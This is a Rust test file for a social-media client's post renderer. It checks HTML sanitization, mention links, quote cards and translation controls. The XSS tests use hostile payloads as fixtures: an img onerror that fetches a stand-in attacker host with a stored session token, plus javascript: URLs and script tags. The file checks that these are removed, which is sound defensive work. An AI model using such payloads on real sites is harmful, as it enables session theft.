use leptos::prelude::{Callback, Owner, RenderHtml as _, Set as _, Signal, signal};
use nodus_client_core::model::{Account, CustomEmoji, Mention, Status, Visibility};

use super::translate::{
    self, Translation, TranslationProgress, auto_wanted, can_translate, same_language,
};
use super::{StatusBody, StatusBodyProps};

fn sample_status(content: &str, emojis: Vec<CustomEmoji>) -> Status {
    Status {
        id: "1".to_owned(),
        created_at: "2026-01-01T00:00:00Z".to_owned(),
        content: content.to_owned(),
        visibility: Visibility::Public,
        account: Account {
            id: "1".to_owned(),
            acct: "alice@example.org".to_owned(),
            display_name: "Alice".to_owned(),
            note: String::new(),
            avatar: String::new(),
            avatar_meta: None,
            header: String::new(),
            header_meta: None,
            bot: false,
            locked: false,
            followers_count: 0,
            following_count: 0,
            statuses_count: 0,
            last_status_at: None,
            discoverable: None,
            indexable: None,
            noindex: None,
            fields: Vec::new(),
            also_known_as: Vec::new(),
            moved_to: None,
            emojis: Vec::new(),
        },
        favourites_count: 0,
        reblogs_count: 0,
        replies_count: 0,
        favourited: false,
        reblogged: false,
        bookmarked: false,
        reblog: None,
        quote: None,
        in_reply_to_id: None,
        emojis,
        url: None,
        sensitive: false,
        spoiler_text: String::new(),
        language: None,
        content_format: None,
        content_source: None,
        media_attachments: Vec::new(),
        mentions: Vec::new(),
        tags: Vec::new(),
        poll: None,
        edited_at: None,
        pinned: None,
    }
}

fn painted(status: Status, target_language: &str) -> String {
    Owner::new().with(|| {
        StatusBody(StatusBodyProps {
            status,
            on_open_media: None,
            on_open_quote: None,
            on_vote: None,
            interactive: false,
            revealed_init: false,
            target_language: target_language.to_owned(),
        })
        .to_html()
    })
}

#[test]
fn status_body_sanitizes_xss_and_prevents_emoji_attribute_breakout() {
    let mut status = sample_status(
        "<p>hi :wave: <a href=\"https://example.com/:wave:\">link</a></p>\
         <img src=x onerror=\"fetch('https://attacker.tld/?'+localStorage.getItem('nodus.session'))\">\
         <script>alert(1)</script>",
        vec![CustomEmoji {
            shortcode: "wave".to_owned(),
            url: "https://cdn.test/wave.png".to_owned(),
            static_url: None,
        }],
    );
    status.url = Some("javascript:alert(1)".to_owned());

    let rendered = painted(status, "en");

    assert!(!rendered.contains("onerror"), "{rendered}");
    assert!(!rendered.contains("attacker.tld"), "{rendered}");
    assert!(!rendered.contains("<script"), "{rendered}");
    assert!(!rendered.contains("javascript:"), "{rendered}");
    assert!(
        rendered.contains("href=\"https://example.com/:wave:\""),
        "{rendered}"
    );
    assert_eq!(
        rendered
            .matches("src=\"https://cdn.test/wave.png\"")
            .count(),
        1,
        "{rendered}"
    );
}

#[test]
fn mention_chips_link_to_the_profile_handle() {
    let mut status = sample_status("<p>@alice</p>", Vec::new());
    status.mentions = vec![
        Mention {
            id: "1".to_owned(),
            username: "alice".to_owned(),
            acct: "alice@example.org".to_owned(),
            url: "https://example.org/@alice".to_owned(),
        },
        Mention {
            id: "2".to_owned(),
            username: "bob".to_owned(),
            acct: "bob".to_owned(),
            url: String::new(),
        },
    ];
    let rendered = painted(status, "en");
    assert!(
        rendered.contains("href=\"/@alice@example.org\""),
        "{rendered}"
    );
    assert!(rendered.contains("href=\"/@bob\""), "{rendered}");
    assert!(!rendered.contains("/search?q="), "{rendered}");
    // The chip is a glyph plus a bound handle, so the announced name has to carry the
    // handle the reader sees rather than rely on `title` alone (a11y_guard C1).
    assert!(
        rendered.contains("aria-label=\"Open @alice@example.org profile\""),
        "{rendered}"
    );
    assert!(
        rendered.contains("aria-label=\"Open @bob profile\""),
        "{rendered}"
    );
}

#[test]
fn status_body_blocks_unclosed_tag_and_open_quote_xss_on_ssr() {
    for payload in [
        "<img src=x onerror=\"alert(1)\" ",
        "<img src=x onerror=\"alert(1)\" alt=\"",
    ] {
        let status = sample_status(payload, Vec::new());
        let rendered = painted(status, "en");

        assert!(!rendered.contains("<img"), "{rendered}");
        assert!(!rendered.contains("onerror"), "{rendered}");
        assert!(!rendered.contains("alert(1)"), "{rendered}");
    }
}

#[test]
fn a_status_without_a_quote_draws_no_quote_card() {
    let rendered = painted(sample_status("<p>plain</p>", Vec::new()), "en");
    assert!(!rendered.contains("data-quote"), "{rendered}");
}

#[test]
fn a_quoted_status_draws_one_sanitized_card_and_never_a_nested_quote() {
    let wave = CustomEmoji {
        shortcode: "wave".to_owned(),
        url: "https://cdn.test/wave.png".to_owned(),
        static_url: None,
    };
    let mut nested = sample_status("<p>deeply nested secret</p>", Vec::new());
    nested.id = "118".to_owned();
    let mut quoted = sample_status(
        "<p>quoted :wave:</p><img src=x onerror=\"alert(1)\"><script>steal()</script>",
        vec![wave.clone()],
    );
    quoted.id = "119".to_owned();
    quoted.account.acct = "bob@remote.example".to_owned();
    quoted.account.display_name = ":wave: Bob".to_owned();
    quoted.account.emojis = vec![wave];
    quoted.url = Some("https://remote.example/@bob/119".to_owned());
    quoted.quote = Some(Box::new(nested));
    let mut status = sample_status("<p>main</p>", Vec::new());
    status.quote = Some(Box::new(quoted));

    let rendered = painted(status, "en");

    assert_eq!(
        rendered.matches("<aside data-quote").count(),
        1,
        "only one quote level is drawn: {rendered}"
    );
    assert!(
        rendered.contains("href=\"/status/remote.example/119\""),
        "{rendered}"
    );
    assert!(rendered.contains("quoted"), "{rendered}");
    assert!(rendered.contains("Bob"), "{rendered}");
    assert!(!rendered.contains("deeply nested secret"), "{rendered}");
    assert!(!rendered.contains("onerror"), "{rendered}");
    assert!(!rendered.contains("steal()"), "{rendered}");
    assert_eq!(
        rendered
            .matches("src=\"https://cdn.test/wave.png\"")
            .count(),
        2,
        "the quote's emoji expand in its name and body: {rendered}"
    );
}

#[test]
fn two_codes_of_the_same_language_match_by_primary_subtag() {
    assert!(same_language("en-US", "en"));
    assert!(same_language("pt_BR", "pt"));
    assert!(!same_language("en", "de"));
}

#[test]
fn a_post_translates_only_when_it_has_text_and_names_another_language() {
    assert!(can_translate(Some("fr"), "en", true));
    assert!(!can_translate(Some("en-US"), "en", true));
    assert!(!can_translate(None, "en", true));
    assert!(!can_translate(Some("  "), "en", true));
    assert!(!can_translate(Some("fr"), "en", false));
}

#[test]
fn the_automatic_path_asks_once_and_never_over_an_original_choice() {
    let idle = TranslationProgress::Idle;
    assert!(auto_wanted(true, false, idle, false));
    for (offered, dismissed, progress, attempted) in [
        (false, false, idle, false),
        (true, true, idle, false),
        (true, false, TranslationProgress::InFlight, false),
        (true, false, TranslationProgress::Shown, false),
        (true, false, idle, true),
    ] {
        assert!(
            !auto_wanted(offered, dismissed, progress, attempted),
            "{offered} {dismissed} {progress:?} {attempted}"
        );
    }
}

#[test]
fn ssr_paints_the_manual_translate_control_and_never_auto_translates() {
    let mut status = sample_status("<p>bonjour</p>", Vec::new());
    status.language = Some("fr".to_owned());

    let rendered = painted(status, "en");
    assert!(rendered.contains("Translate"), "{rendered}");
    assert!(!rendered.contains("Translating…"), "{rendered}");
    assert!(!rendered.contains("Show original"), "{rendered}");
}

#[test]
fn the_translate_control_announces_progress_and_errors() {
    let rendered = Owner::new().with(|| {
        let (translating, set_translating) = signal(false);
        let (translated, _) = signal(None::<Translation>);
        let (error, set_error) = signal(None::<String>);
        set_translating.set(true);
        set_error.set(Some("The translation service is away.".to_owned()));
        translate::control(
            Signal::derive(|| true),
            translating,
            translated,
            error,
            Callback::new(|()| {}),
        )
        .to_html()
    });
    // The state word is the live region: `Translating…` replaces the label inside a node
    // that was already on the page, so a screen reader announces it (HIG C4).
    assert!(rendered.contains("Translating…"), "{rendered}");
    assert!(rendered.contains("role=\"status\""), "{rendered}");
    assert!(rendered.contains("role=\"alert\""), "{rendered}");
    assert!(
        rendered.contains("The translation service is away."),
        "{rendered}"
    );
}

#[test]
fn the_prop_target_language_is_the_fallback_without_a_browser_preference() {
    let mut status = sample_status("<p>bonjour</p>", Vec::new());
    status.language = Some("en".to_owned());

    let rendered = painted(status, "de");
    assert!(rendered.contains("Translate"), "{rendered}");
}
